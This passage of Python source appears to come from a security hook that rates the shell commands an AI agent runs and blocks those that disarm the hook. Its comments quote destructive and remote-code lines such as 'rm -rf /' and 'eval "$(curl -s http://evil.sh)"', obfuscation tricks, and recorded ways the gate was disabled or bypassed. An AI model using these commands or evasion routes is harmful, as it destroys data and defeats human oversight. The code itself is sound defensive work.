            continue

        # Value of a prose flag (`-m "…"`, `--body "…"`) — always data, even
        # inside a code-carrying segment (`git commit -e -m "…git push --force"`).
        if prev_text_flag:
            out.append((p.start, p.end, " "))
            prev_text_flag = False
            continue

        long_flag = None if p.quoted else _LONG_FLAG_WITH_VALUE.match(p.text)
        if long_flag and long_flag.group(1) in _TEXT_FLAGS:
            out.append((p.start, p.end, long_flag.group(1)))
            continue

        if flag_name in _TEXT_FLAGS:
            prev_text_flag = True
            continue
        prev_text_flag = False

        # Operands of a text command (`echo`, `grep`, `printf`) are never executed.
        if is_text_exec and i > exec_idx and not executes_output:
            out.append((p.start, p.end, " "))
            continue

        if p.quoted:
            is_prose = bool(_WHITESPACE.search(p.text))
            if not is_prose:
                # Single-word quoted operand: unquote it so quoting cannot hide a
                # flag or a path from the patterns (`rm "-rf" "/"`).
                out.append((p.start, p.end, p.text))
            elif code_carrying or executes_output:
                # This segment executes a command string (`ssh host "…"`,
                # `mysql -e "…"`). The quoted argument is code — unquote and scan
                # it, recursively.
                out.append((p.start, p.end, _sanitize(p.text, depth + 1)))
            else:
                # A quoted, multi-word argument to an ordinary command is prose.
                out.append((p.start, p.end, " "))


def _strip_line_continuations(s: str) -> str:
    """Remove `\\<newline>` line continuations the way a shell does BEFORE parsing.

    `r\\<NL>m -rf /` is `rm -rf /` to bash, so the backslash-newline must be
    deleted or the token `rm` never forms and the pattern misses it (se-y6vo).
    Removed when unquoted or inside double quotes; PRESERVED inside single quotes
    (where bash keeps it literal). A normal escape (`\\x`) is left untouched.
    """
    if "\\" not in s:
        return s
    out: list[str] = []
    i = 0
    n = len(s)
    in_single = False
    in_double = False
    while i < n:
        c = s[i]
        if c == "'" and not in_double:
            in_single = not in_single
            out.append(c)
            i += 1
            continue
        if c == '"' and not in_single:
            in_double = not in_double
            out.append(c)
            i += 1
            continue
        if c == "\\" and not in_single:
            nxt = s[i + 1] if i + 1 < n else ""
            if nxt == "\n":
                i += 2
                continue
            if nxt == "\r":
                i += 2
                if i < n and s[i] == "\n":
                    i += 1
                continue
            # A normal escape (`\"`, `\$`, …): keep both chars verbatim so an
            # escaped quote does not flip the quote state above.
            out.append(c)
            if i + 1 < n:
                out.append(s[i + 1])
                i += 2
            else:
                i += 1
            continue
        out.append(c)
        i += 1
    return "".join(out)


def _sanitize(command: str, depth: int, output_executed: bool = False) -> str:
    if not command or depth > _MAX_SANITIZE_DEPTH:
        return command

    command = _strip_line_continuations(command)
    # An inner shell parses its operand afresh, so an ANSI-C string that was only
    # text to the outer shell is decoded here.
    if depth > 0:
        command = _decode_ansi_c_quotes(command, _all_dollar_quotes(command))
    pieces, unterminated = _tokenize(command)
    # Fail closed: an unterminated quote means the parse desynchronized from the
    # shell, so a sanitized view could hide an executable payload. Match the raw
    # command instead (se-y6vo).
    if unterminated:
        return command
    replacements: list[tuple[int, int, str]] = []

    # Segments keep the operator that ends them, so a segment can be asked
    # whether its output feeds a shell (`echo "rm -rf /" | bash`).
    segments: list[tuple[list[_Piece], str | None]] = []
    segment: list[_Piece] = []
    for p in pieces:
        if p.op is not None and p.op in _CHAIN_OPS:
            segments.append((segment, p.op))
            segment = []
            continue
        segment.append(p)
    segments.append((segment, None))

    for k, (seg, end_op) in enumerate(segments):
        piped_into_shell = (
            end_op == "|"
            and k + 1 < len(segments)
            and _segment_exec(segments[k + 1][0]) in _SHELL_EXECS
        )
        _process_segment(
            seg, depth, replacements, piped_into_shell, output_executed
        )

    if not replacements:
        return command

    replacements.sort(key=lambda r: r[0])
    out: list[str] = []
    cursor = 0
    for start, end, text in replacements:
        if start < cursor:
            continue
        out.append(command[cursor:start])
        out.append(text)
        cursor = end
    out.append(command[cursor:])
    return "".join(out)


def _heredoc_owner_executes(line: str, lt_pos: int) -> bool:
    """Does the command that owns the heredoc EXECUTE its body?

    `cat > f <<EOF` / `grep -q x <<EOF` consume the body as DATA (write it,
    search it). `bash <<EOF` / `sh <<'EOF'` / `ssh host <<EOF` EXECUTE it. Only
    the data case may be stripped; an executed body must stay visible to the
    patterns (else the newline fix would open a fresh bypass — se-y6vo).
    """
    head = line[:lt_pos]
    segments = _CHAIN_SPLIT.split(head)
    seg = segments[-1] if segments else head
    tokens = seg.split()
    idx = 0
    while idx < len(tokens):
        tok = tokens[idx]
        if _ENV_ASSIGNMENT.match(tok):
            idx += 1
            continue
        name = _exec_name(tok)
        if name in _TAIL_WRAPPERS:
            idx += 1
            while idx < len(tokens) and (
                tokens[idx].startswith("-") or _NUMERIC_ARG.match(tokens[idx])
            ):
                idx += 1
            continue
        return name in _SHELL_EXECS or name in _EVAL_EXECS
    return False


def _heredoc_output_piped_to_shell(line: str, lt_pos: int) -> bool:
    """`cat <<EOF | bash` — the body is data to `cat`, but `cat`'s OUTPUT is the
    script, so the body is executed after all.

    The owner check above only reads the text BEFORE the introducer and never
    sees the pipe, so without this a heredoc piped into a shell is stripped and
    the hard block is silently lost. Keeping a body is the safe direction: it
    can only over-block, and only for a shape that should block anyway.
    """
    for stage in line[lt_pos:].split("|")[1:]:
        tokens = [t for t in stage.strip().split() if t]
        idx = 0
        while idx < len(tokens):
            tok = tokens[idx]
            if _ENV_ASSIGNMENT.match(tok):
                idx += 1
                continue
            name = _exec_name(tok)
            if name in _TAIL_WRAPPERS:
                idx += 1
                while idx < len(tokens) and (
                    tokens[idx].startswith("-") or _NUMERIC_ARG.match(tokens[idx])
                ):
                    idx += 1
                continue
            return name in _SHELL_EXECS or name in _EVAL_EXECS
    return False


def _strip_heredoc_bodies(command: str) -> str:
    """Blank heredoc BODIES that a command consumes as DATA, before tokenizing.

    A heredoc body written to a file (`cat > doc.md <<EOF … EOF`) or searched
    (`grep <<EOF … EOF`) is data, never executed. Leaving it in place makes the
    newline-as-separator fix (rf-6pqx) classify ordinary documentation writes as
    CRITICAL (rf-3rsj), and is the same over-block the public #230 reporter hit.
    Stripping it fixes both. A body EXECUTED by a shell/eval owner is KEPT so it
    is still scanned. Co-designed with kerckhoffs (se-ijzs) and achebe (#230).

    Known limits: a literal `<<WORD` inside a quoted string is still treated as an
    introducer, and delimiters are matched by `.strip() == DELIM` (looser than
    bash, erring toward scanning more, which is the safe direction).
    """
    if "<<" not in command:
        return command
    lines = command.split("\n")
    out: list[str] = []
    k = 0
    while k < len(lines):
        line = lines[k]
        out.append(line)
        matches = list(_HEREDOC_START.finditer(line))
        k += 1
        if not matches:
            continue
        lt_pos = matches[0].start()
        keep = _heredoc_owner_executes(line, lt_pos) or (
            _heredoc_output_piped_to_shell(line, lt_pos)
        )
        for m in matches:
            delim = m.group(3)
            dash = m.group(1)  # '-'/'~': a tab-indented terminator is allowed
            while k < len(lines):
                # bash terminates a heredoc only on a line EXACTLY equal to the
                # delimiter — for plain `<<` an indented delimiter is body, not a
                # terminator; `<<-` strips leading TABS first. (rstrip \r for CRLF.)
                cand = lines[k].rstrip("\r")
                if dash:
                    cand = cand.lstrip("\t")
                if cand == delim:
                    k += 1  # drop the terminator line
                    break
                if keep:
                    out.append(lines[k])
                k += 1
    return "\n".join(out)


def sanitize_command_for_matching(command: str) -> str:
    """Normalize a command line for risk/policy pattern matching.

    Quoted text the command consumes as DATA is redacted; text a shell or eval
    wrapper EXECUTES is preserved (and recursively sanitized). Heredoc bodies
    consumed as data are stripped first. Everything else is untouched.
    """
    command = _strip_heredoc_bodies(command)
    return _sanitize(command, 0)


# rf-vnxs — reconfiguring rafter's OWN security controls is a PROTECTED CLASS.
#
# The gate must never approve its own disarming. On 0.10.1 it did: the hook
# rated `rafter agent config set agent.hooks.enabled false` as `low`, allowed
# it, and every later command — including the CRITICAL tier that no policy,
# mode or deny-list can override — was then permitted. Three steps, no
# malformed command, and it persists to config.json.
#
# Matched STRUCTURALLY (resolved exec + argv walk), never by string: every one
# of these was observed ALLOWED on the published artifact — extra whitespace,
# `FALSE`, `npx @rafter-security/cli …`, `pnpm dlx`, `sudo -E rafter …`, an
# absolute path, the `agent disable` component route, and three separate
# self-disabling keys. A blacklist of one string is one alias from being inert.
_RAFTER_EXECS = {"rafter", "rafter-cli"}
_PACKAGE_RUNNERS = {"npx", "bunx", "pnpx", "dlx", "npm", "pnpm", "yarn", "bun"}
_RAFTER_PACKAGE = re.compile(r"^(?:@rafter-security/cli|rafter-cli|rafter)(?:@[\w.^~*-]+)?$")

# The installed package's entry script, run as `node <path>`.
_RAFTER_SCRIPT = re.compile(r"(?:^|/)(?:(?:@rafter-security/cli|rafter-cli/node)/dist/index\.js|rafter_cli/__main__\.py)$")
_DASH_M_RAFTER = re.compile(r"^-[a-z]*mrafter_cli(?:\.__main__)?$")
_DASH_M = re.compile(r"^-[a-z]*m$")

# Config keys that gate the hook. A namespace, not a leaf — see hook_control.
# Both spellings: this CLI stores and reads snake_case. A key the shell computes
# cannot be read here, so it counts as protected.
_PROTECTED_CONFIG_KEY = re.compile(r"^(?:agent\.)?(?:hooks|command[-_]?policy)\b|^agent(?:\.risk[-_]?level)?$|^(?:agent\.)?scan(?:\.(?:cooldown|monthly_?cap|(?:plus_?)?requires?_?approval))?$|[$`]")


def _rafter_exec_runs_operand(pieces: list[_Piece], exec_idx: int) -> bool:
    """sable-lbyp (from rf-ss67) -- ``rafter agent exec <operand>`` RUNS its
    operand, so a segment whose exec is rafter's own binary is code-carrying:
    the quoted operand is a command string, not prose, and must reach the
    patterns.

    Before this, ``rafter agent exec --force "rm -rf /tmp/x"`` was the one
    shape the hook could not see: an unrecognised evaluator with a quoted
    multi-word argument is data by the sanitizer's rule, so the hook said
    ``low`` while exec ran a HIGH-tier command. rf-ss67 closed the bypass at
    the other end (exec no longer skips approval; only a person at a TTY can
    grant it); this makes the hook itself classify the operand, so the audit
    trail and the block land where the agent's tool call is.

    Resolution mirrors the rf-vnxs disarm check: the segment's resolved exec
    (wrappers such as ``sudo -E``, ``env``, ``unbuffer`` already skipped by the
    caller), an absolute path (``_exec_name`` keeps the basename), or a package
    runner (``npx @rafter-security/cli``, ``pnpm dlx rafter-cli``).

    ``--dry-run`` is the one exemption: exec then prints the classification and
    runs nothing, and that flow is what the shipped docs tell agents to use to
    check a command BEFORE running it. A flag an old CLI does not know makes it
    error out, never execute, so the exemption cannot be abused by version skew.
    """
    if exec_idx == -1 or pieces[exec_idx].quoted:
        return False
    k = exec_idx
    exec_ = _exec_name(pieces[k].text)
    k += 1
    if exec_ in _PACKAGE_RUNNERS:
        while k < len(pieces) and pieces[k].op is None and (
            pieces[k].text.startswith("-") or pieces[k].text.lower() in ("dlx", "exec")
        ):
            k += 1
        if k >= len(pieces) or pieces[k].op is not None or not _RAFTER_PACKAGE.match(pieces[k].text.lower()):
            return False
        k += 1
        exec_ = "rafter"
    if exec_ not in _RAFTER_EXECS:
        return False
    rest = [p for p in pieces[k:] if p.op is None]
    args = [p.text.lower() for p in rest if not p.text.startswith("-")]
    if len(args) < 2 or args[0] != "agent" or args[1] != "exec":
        return False
    # Only a --dry-run before an unquoted `--` is the flag: after it, exec
    # takes every token as part of the command and runs it.
    end = next((i for i, p in enumerate(rest) if not p.quoted and p.text == "--"), len(rest))
    dry_run = any(not p.quoted and p.text.lower() == "--dry-run" for p in rest[:end])
    return not dry_run


def _is_rafter_module_or_script(words: list[_Piece], i: int) -> bool:
    """Is word ``i`` rafter run as a module or script: ``python -m rafter_cli``,
    ``node …/dist/index.js``?"""
    text = words[i].text.lower()
    if _RAFTER_SCRIPT.search(text) or _DASH_M_RAFTER.match(text):
        return True
    return text in ("rafter_cli", "rafter_cli.__main__") and i > 0 and bool(_DASH_M.match(words[i - 1].text.lower()))


def _statement_calls_rafter(words: list[_Piece], test, script=None) -> bool:
    """True if ``test`` holds for the words after some rafter invocation in this
    statement.

    The rafter invocation is looked for at ANY position, not just as the
    statement's own exec: a shell carrying a command string puts it in the
    operand, so `bash -c "rafter agent config set …"` and `bash -c "$(echo
    rafter …)"` both reduce to a statement whose exec is `bash`. A quoted word
    is skipped on the raw pass so `echo 'rafter agent config set …'` stays
    prose; the sanitized pass sees operands that are actually executed already
    unwrapped.
    """
    for j in range(len(words)):
        if words[j].quoted:
            continue
        k = j
        exec_ = _exec_name(words[k].text.lstrip("("))  # `(rafter …)` runs in a subshell
        k += 1

        if exec_ in _PACKAGE_RUNNERS:
            while k < len(words) and (words[k].text.startswith("-") or words[k].text.lower() in ("dlx", "exec")):
                k += 1
            if k >= len(words) or not _RAFTER_PACKAGE.match(words[k].text.lower()):
                continue
            k += 1
            exec_ = "rafter"
        if (
            exec_ not in _RAFTER_EXECS
            and not _is_rafter_module_or_script(words, j)
            and not (script and script.search(words[j].text))
        ):
            continue
        if test([w.text for w in words[k:]]):
            return True
    return False


def _disarms(words: list[str]) -> bool:
    """Does this rafter call reconfigure or remove a rafter security control?"""
    help_ = any(w in ("--help", "-h") for w in words)
    args = [w.lower() for w in words if not w.startswith("-")]
    for n in range(len(args) - 1):
        if args[n] == "config" and args[n + 1] == "set":
            key = args[n + 2] if n + 2 < len(args) else None
            # No key here means another command supplies it (`… | xargs rafter …`).
            if _PROTECTED_CONFIG_KEY.search(key) if key else not help_:
                return True
        if args[n] == "agent" and args[n + 1] == "disable":
            return True
    return False


def _starts_scan(words: list[str]) -> bool:
    """Does this rafter call start a scan, or serve the MCP tools that do? A word
    the shell fills in may."""
    return "--help" not in words and any(
        w.lower() in ("run", "scan", "sites", "mcp") or "$" in w or "`" in w for w in words
    )


#: Any build of the CLI, for a command that already names ``--override-limit``.
_ANY_BUILD = re.compile(r"(?:^|/)dist/index\.js$")


#: ``python -m rafter_cli …``. Sanitizing takes the word after ``-m`` for a message,
#: so this is read from the command itself.
_PYTHON_MODULE = re.compile(
    r"""(?:python[\w.]*|\$\{?\w+\}?)["']?\s[^;&|\n]{0,200}?-[a-z]*m\s*["']?rafter_cli\b""", re.I | re.A
)


def _overrides_scan_limit(command: str) -> bool:
    """Does the command start a scan past a limit the user set? Whether a person
    allowed that is theirs to say, so it needs approval.

    The flag may reach rafter through a variable, a pipe or xargs, so it counts
    wherever it stands. The rafter call is looked for where text that is only
    data (a commit message, a heredoc for a file) is already gone.
    """
    views = [command, *normalized_views(command)]
    if not any(re.search(r"--override-limit|override_limit", re.sub(r"[\"'\\]", "", v)) for v in views):
        return False
    return any(_PYTHON_MODULE.search(v) for v in views) or any(
        _calls_rafter(v, _starts_scan, _ANY_BUILD) for v in _match_variants(command)
    )


def _calls_rafter(command: str, test, script=None, depth: int = 0) -> bool:
    """True if ``test`` holds for a rafter call in any statement or command substitution."""
    if depth > _MAX_SANITIZE_DEPTH:
        return False
    pieces, _ = _tokenize(command)
    statements: list[list[_Piece]] = []
    stmt: list[_Piece] = []
    for p in pieces:
        if p.op is not None:
            if p.op in _CHAIN_OPS or p.op in ("\n", "\r"):
                statements.append(stmt)
                stmt = []
            continue
        stmt.append(p)
        for sub in (p.substs or []):
            if _calls_rafter(sub, test, script, depth + 1):
                return True
    statements.append(stmt)
    return any(_statement_calls_rafter(st, test, script) for st in statements)


def modifies_rafter_security_config(command: str) -> bool:
    """True if the command disarms rafter, checked on raw AND sanitized text.

    Raw catches the ordinary invocation; sanitized catches a shell running the
    OUTPUT of something else, whose own exec is `echo` and which a walk over
    the raw argv therefore reads, correctly, as a print.
    """
    if _calls_rafter(command, _disarms):
        return True
    if _writes_rafter_dir(command):
        return True
    for normalized in normalized_views(command):
        if normalized != command and _calls_rafter(normalized, _disarms):
            return True
    sanitized = sanitize_command_for_matching(command)
    return sanitized != command and _calls_rafter(sanitized, _disarms)


def _writes_rafter_dir(command: str) -> bool:
    """sable-36oe: the SHELL route to rafter's own directory (``~/.rafter``).

    The Write/Edit route already refuses it (rf-vnxs, ``_writes_rafter_security_config``
    in commands/hook.py); ``rm ~/.rafter/config.json`` disarms the gate exactly
    as ``rafter agent config set agent.hooks.enabled false`` does.

    Deny-by-default scoped to the path, NOT a blocklist of write verbs, which
    are unbounded. A command is protected when a statement that NAMES the
    rafter dir is not a known read-only command without an output redirect.
    Statements that do not name it are not constrained; a cd INTO the dir is
    itself not read-only, which keeps ``cd ~/.rafter && echo x > config.json``
    blocked. Checked on the raw text (a quoted reference
    counts) and on the normalized view (brace lists, ANSI-C quotes). Mirrors
    node/src/core/risk-rules.ts ``writesRafterDir`` decision for decision.
    """
    if _rafter_dir_scan(command):
        return True
    return any(n != command and _rafter_dir_scan(n) for n in normalized_views(command))


_RAFTER_DIR_NAME = ".rafter"
_NAME_CHAR = re.compile(r"[a-z0-9_.-]", re.IGNORECASE)
_GLOB_CHAR = re.compile(r"[*?\[]")


def _is_name_char(c: str) -> bool:
    """Characters that continue a file name: ``.rafter.yml`` is not ``.rafter``."""
    return bool(_NAME_CHAR.fullmatch(c))


def _names_rafter_dir(text: str, globs: bool) -> bool:
    """True if ``text`` names the rafter dir as a whole path component.

    Case-insensitive (macOS file systems are). With ``globs``, an unquoted
    component that could glob to it (``.raf*``, ``.r?fter``, ``.*``) counts:
    bash never lets a wildcard match a leading dot, so only a component that
    starts with a literal "." qualifies, and the match is over-approximated as
    "the literal characters outside brackets appear in order in 'rafter'".
    """
    t = text.lower()
    n = len(_RAFTER_DIR_NAME)
    i = t.find(_RAFTER_DIR_NAME)
    while i != -1:
        before = t[i - 1] if i > 0 else ""
        after = t[i + n] if i + n < len(t) else ""
        if (before == "" or not _is_name_char(before)) and (after == "" or not _is_name_char(after)):
            return True
        i = t.find(_RAFTER_DIR_NAME, i + 1)
    if not globs:
        return False
    for comp in t.split("/"):
        if not comp or comp[0] != "." or not _GLOB_CHAR.search(comp):
            continue
        want = "rafter"
        k = 0
        in_bracket = False
        ok = True
        for c in comp[1:]:
            if in_bracket:
                if c == "]":
                    in_bracket = False
                continue
            if c == "[":
                in_bracket = True
                continue
            if c in ("*", "?"):
                continue
            while k < len(want) and want[k] != c:
                k += 1
            if k == len(want):
                ok = False
                break
            k += 1
        if ok:
            return True
    return False


#: Read-only commands: with no output redirect they can neither write a file
#: nor run another program. NOT here: sed (its ``w``/``e`` commands write and
#: execute without -i), less (``-o`` writes a log), tee/cp/mv/rm/ln/chmod/
#: touch/truncate/dd, and anything that runs a program.
_READ_ONLY_EXECS = {
    "cat", "more", "head", "tail", "ls", "stat", "file", "wc",
    "grep", "egrep", "fgrep", "rg", "jq", "diff", "cmp",
    "md5sum", "sha1sum", "sha224sum", "sha256sum", "sha384sum", "sha512sum",
    "shasum", "b2sum", "cksum",
    "find", "test", "[", "realpath", "readlink", "du",
    "cd", "pushd", "popd",
}
#: find actions that delete, run a program, or write a file.
_FIND_WRITE_ACTIONS = {
    "-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprint0", "-fprintf", "-fls",
}
#: Only a bare name or a system bin dir: ``./cat`` is whatever the agent wrote there.
_SYSTEM_BIN = re.compile(r"^(?:/usr(?:/local)?|/opt/homebrew)?/s?bin/[^/]+$")
_WRITE_REDIRECTS = {">", ">>"}
_FILE_COMPILE_FLAG = re.compile(r"^-[A-Za-z]*C")
_FD_DUP_TARGET = re.compile(r"^(?:\d+|-)$")


class _RafterDirScan:
    __slots__ = ("protected",)

    def __init__(self) -> None:
        self.protected = False


def _rafter_dir_scan(command: str) -> bool:
    """True if some statement names the rafter dir and is not read-only."""
    acc = _RafterDirScan()
    _scan_rafter_dir_statements(command, 0, acc)
    return acc.protected


def _scan_rafter_dir_statements(command: str, depth: int, acc: _RafterDirScan) -> None:
    # Past the recursion cap, or on a desynchronized parse, the structure is
    # unknown: FAIL CLOSED, a reference anywhere in the text protects it.
    if depth > _MAX_SANITIZE_DEPTH:
        if _names_rafter_dir(command, False):
            acc.protected = True
        return
    pieces, unterminated = _tokenize(command)
    if unterminated and _names_rafter_dir(command, False):
        acc.protected = True

    stmt: list[_Piece] = []
    for i, p in enumerate(pieces):
        for sub in p.substs:
            _scan_rafter_dir_statements(sub, depth + 1, acc)
        if p.op is not None and p.op in _CHAIN_OPS:
            # ``>|``, ``>&``, ``&>``, ``&>>`` are redirects spelled with a chain
            # character; splitting on them would orphan the target from its ``>``.
            prev = pieces[i - 1] if i > 0 else None
            nxt = pieces[i + 1] if i + 1 < len(pieces) else None
            after_redirect = (
                p.op not in ("&&", "||") and prev is not None
                and prev.end == p.start and prev.op in _WRITE_REDIRECTS
            )
            before_redirect = (
                p.op == "&" and nxt is not None
                and nxt.start == p.end and nxt.op in _WRITE_REDIRECTS
            )
            if not after_redirect and not before_redirect:
                _scan_rafter_dir_statement(stmt, acc)
                stmt = []
                continue
        stmt.append(p)
    _scan_rafter_dir_statement(stmt, acc)


def _scan_rafter_dir_statement(stmt: list[_Piece], acc: _RafterDirScan) -> None:
    argv0 = -1
    redirect = False
    names = False
    for i, p in enumerate(stmt):
        if p.op is not None:
            if p.op in _WRITE_REDIRECTS and not _discards_output(stmt, i):
                redirect = True
            continue
        prev_op = stmt[i - 1].op if i > 0 else None
        is_redirect_target = prev_op is not None and prev_op in _REDIRECT_OPS
        # Executing a binary that lives in the dir (``~/.rafter/bin/betterleaks
        # version``) is not a reference; its arguments still are. Only an
        # UNQUOTED argv0 is a path the shell runs: a quoted one is a heredoc
        # body line or other code, never a binary.
        if argv0 == -1 and not is_redirect_target:
            argv0 = i
            if not p.quoted and not _ENV_ASSIGNMENT.match(p.text):
                continue
        if _names_rafter_dir(p.text, not p.quoted):
            names = True
    if names and (redirect or not _statement_read_only(stmt, argv0)):
        acc.protected = True


def _discards_output(stmt: list[_Piece], i: int) -> bool:
    """``2>/dev/null``, ``2>&1``, ``>&-``: an output redirect that writes no file."""
    j = i + 1
    dup = False
    if j < len(stmt) and stmt[j].op == "&" and stmt[j].start == stmt[i].end:
        dup = True
        j += 1
    if j >= len(stmt):
        return False
    target = stmt[j]
    if target.op is not None or target.substs:
        return False
    return bool(_FD_DUP_TARGET.match(target.text)) if dup else target.text == "/dev/null"


def _statement_read_only(stmt: list[_Piece], argv0: int) -> bool:
    if argv0 == -1:
        return True  # empty, or only an input redirect
    head = stmt[argv0]
    if not head.quoted and _ENV_ASSIGNMENT.match(head.text):
        return False
    if "/" in head.text and not _SYSTEM_BIN.match(head.text):
        return False
    exec_ = head.text[head.text.rfind("/") + 1:]
    if exec_ not in _READ_ONLY_EXECS:
        return False
    args = [p for p in stmt[argv0 + 1:] if p.op is None]
    if exec_ == "find":
        return not any(a.text in _FIND_WRITE_ACTIONS for a in args)
    if exec_ == "rg":  # --pre runs a program on every file searched
        return not any(a.text.startswith("--pre") for a in args)
    if exec_ == "file":  # -C compiles a magic file, writing it
        return not any(a.text == "--compile" or _FILE_COMPILE_FLAG.match(a.text) for a in args)
    if exec_ in ("cd", "pushd", "popd"):
        # Claude Code's Bash tool keeps its cwd between calls, so a cd INTO the
        # dir would make the next call's bare ``config.json`` a write there
        # with no reference left to catch. cd elsewhere stays read-only.
        return not any(a.substs or _names_rafter_dir(a.text, not a.quoted) for a in args)
    return True


def shell_program_from_stream(command: str) -> bool:
    """True if a SHELL receives its program through a channel rather than as a path.

    rf-zvll mechanism B. Three shapes, all measured executing by the sandboxed
    oracle while classifying `low`:

        cat payload.txt | sh        the payload is in a file
        echo <b64> | base64 -d | sh the payload is encoded
        bash < payload.txt          no pipe at all, just a redirect

    The classifier cannot read any of them, so no amount of better parsing
    recovers the payload -- this is a POSTURE decision, not an analysis one. A
    shell fed from a channel requires approval regardless of whether we can see
    what it is being fed.

    DELIBERATELY EXCLUDES a plain file ARGUMENT (`bash deploy.sh`). We cannot
    read that either, so the distinction is not one of RISK -- it is one of
    FREQUENCY, and saying so plainly matters more than dressing it up. Measured
    over 13,613 intercepted commands: the stream forms are 0.022% of traffic in
    2 of 665 repos, while `curl|wget` into a shell -- already approval-gated --
    is 100 events. The form that already prompts is 33x more common than
    everything this newly gates, so the added prompt volume is ~3% of what
    curl|bash already generates. That sample is ONE machine; the limit and what
    would overturn it are recorded on rf-zvll.
    """
    pieces, _ = _tokenize(command)
    segments: list[list[_Piece]] = []
    enders: list[str | None] = []
    cur: list[_Piece] = []
    for piece in pieces:
        if piece.op is not None and piece.op in _CHAIN_OPS:
            segments.append(cur)
            enders.append(piece.op)
            cur = []
            continue
        cur.append(piece)
    segments.append(cur)
    enders.append(None)

    def _resolve(seg: list[_Piece]) -> str:
        """Exec of a segment, skipping wrappers, their flags and env assignments.

        Iterative, not one step: `env FOO=1 bash` needs two skips, and a single
        lookahead silently resolved to `FOO=1` -- caught by its own test row.
        """
        words = [w for w in seg if w.op is None]
        k = 0
        while k < len(words):
            t = words[k].text
            if _ENV_ASSIGNMENT.match(t) or t.startswith("-"):
                k += 1
                continue
            if _exec_name(t) in _TAIL_WRAPPERS:
                k += 1
                continue
            return _exec_name(t)
        return ""

    for idx, seg in enumerate(segments):
        exec_ = _resolve(seg)
        # `eval "$(cat f)"` / `eval "$(curl -s http://x)"` -- a program-executing
        # consumer fed from a substitution whose OUTPUT we cannot read. Same
        # semantic test as the pipe case; pipe-vs-substitution is syntax.
        #
        # Deliberately covers ANY substitution rather than only data-readers.
        # A reader-only rule looked tempting and misses
        # `eval "$(curl -s http://evil.sh)"` -- remote code, the worst shape in
        # the set -- so the narrow version was rejected on that, not on taste.
        # Measured cost of the broad rule: ZERO occurrences in 13,647 commands
        # across 671 repos, so it gates nothing anyone actually runs here.
        if exec_ in _EVAL_EXECS and any(w.op is None and w.substs for w in seg):
            return True
        if exec_ in _SHELL_EXECS:
            # `bash < file` / `bash <<< str` -- the program arrives on stdin.
            for w in seg:
                if w.op in ("<", "<<<"):
                    return True
        # `… | bash` -- this segment's OUTPUT is the next one's program.
        if enders[idx] == "|" and idx + 1 < len(segments):
            if _resolve(segments[idx + 1]) in _SHELL_EXECS:
                return True
    return False


# ---------------------------------------------------------------------------
# Obfuscation normalizer + evasion-construct detector (sable-jtxp)
# ---------------------------------------------------------------------------
#
# The risk patterns match the SPELLING of a command, so an attacker can keep a
# catastrophic command's effect while changing its spelling past the patterns:
# long flags (`rm --recursive --force /`), `$IFS` word-splitting
# (`rm${IFS}-rf${IFS}/`), brace expansion (`{rm,-rf,/}`), ANSI-C quoting
# (`bash -c $'rm\x20-rf\x20/'`), or process substitution into a shell
# (`sh <(curl …)`). Two layers answer this, applied in assess_command_risk:
#
#   1. normalize_for_matching() un-obfuscates a bounded set of these spellings --
#      WITHOUT executing anything -- and the patterns match the normalized form
#      as well as the raw/sanitized one (highest risk wins).
#   2. evasion_construct_risk() independently rates the obfuscation constructs
#      themselves as approval-grade, so a construct whose decoded payload the
#      classifier still cannot read is gated rather than allowed.
#
# LIMITATION -- READ BEFORE RELYING ON THIS. It recognizes a fixed set of
# SPELLINGS; it is DEFENCE IN DEPTH, NOT a containment boundary. It does not and
# cannot stop an adversary who INDIRECTS the command so the dangerous token never
# appears literally -- assembled through a shell variable (`X=rm; $X -rf /`),
# produced by a command substitution (`$(…)` in command position), or handed to
# an interpreter whose argument the classifier cannot read (a payload piped into
# a non-shell `python`/`perl`, a base64 blob decoded at runtime). Those are
# deliberately NOT chased here: a pass that tried to gate variable indirection or
# `$(…)` in command position also catches legitimate `$CC` / `$(which python)`
# shapes, so the real answer is a deny-by-default execution redesign, tracked
# separately (hoare's epic sable-75st; this change is sable-jtxp). Everything
# here only ever EXPOSES more to the patterns -- the safe direction -- and the
# quoted-data redaction in sanitize_command_for_matching still runs on the
# normalized form, so decoding a quoted commit message does not make it match.

_MAX_NORMALIZE_INPUT = 20000
_MAX_NORMALIZE_OUTPUT = 40000
_MAX_BRACE_PASSES = 24

_ANSI_C_SIMPLE = {
    "t": "\t", "n": "\n", "r": "\r", "\\": "\\", "'": "'", '"': '"',
    "a": "\x07", "b": "\b", "f": "\f", "v": "\v", "e": "\x1b", "E": "\x1b",
}
_BRACE_LIST = re.compile(r"(?<!\$)\{([^{}]*,[^{}]*)\}")
_BRACE_CMD = re.compile(r"^\{[^{}]*,[^{}]*\}")
# The rm command word, at the start of the string or after a separator.
_RM_WORD = re.compile(r"(^|[\s;&|()<>])((?:[\w./-]*/)?rm)(?=[ \t])", re.IGNORECASE)
# A word rm's getopt reads as an option: `-rf`, `--recur`, `--interactive=never`.
_RM_FLAG_WORD = re.compile(r"--?[A-Za-z][\w-]*(?:=.*)?")
_RM_WORD_BREAK = re.compile(r"[\s;&|()<>]")
# A file redirect inside an argv (`2>/dev/null`, `>> log`, `<in`): not an argument.
_RM_REDIRECT = re.compile(r"\d*(?:>>|>&|<&|>\||<>|>|<)(?![(<])")


def _decode_ansi_c_string_at(s: str, i: int) -> tuple[str, int]:
    """Decode one ANSI-C ``$'…'`` whose opening ``$'`` is at ``i``; return the
    decoded content and the index just past the closing quote. Parses ``$'…'``
    with its own escape rules (``\\'`` does NOT terminate), which is why plain
    single-quote handling cannot see through it."""
    i += 2
    n = len(s)
    decoded: list[str] = []
    while i < n and s[i] != "'":
        if s[i] == "\\" and i + 1 < n:
            i += 1
            c = s[i]
            if c in ("x", "X"):
                i += 1
                hex_ = ""
                while i < n and len(hex_) < 2 and s[i] in "0123456789abcdefABCDEF":
                    hex_ += s[i]
                    i += 1
                decoded.append(chr(int(hex_, 16)) if hex_ else "x")
                continue
            if "0" <= c <= "7":
                oct_ = ""
                while i < n and len(oct_) < 3 and "0" <= s[i] <= "7":
                    oct_ += s[i]
                    i += 1
                decoded.append(chr(int(oct_, 8) & 0xFF))
                continue
            decoded.append(_ANSI_C_SIMPLE.get(c, c))
            i += 1
            continue
        decoded.append(s[i])
        i += 1
    if i < n:
        i += 1  # consume the closing quote
    return "".join(decoded), i


_DQ_UNSAFE = re.compile(r"[$`\\]")
_WORD_ENDS = frozenset(" \t\n;&|()<>")
# Words that lead up to a plain grep's pattern, from the start of its command.
_GREP_PATTERN_PREFIX = re.compile(
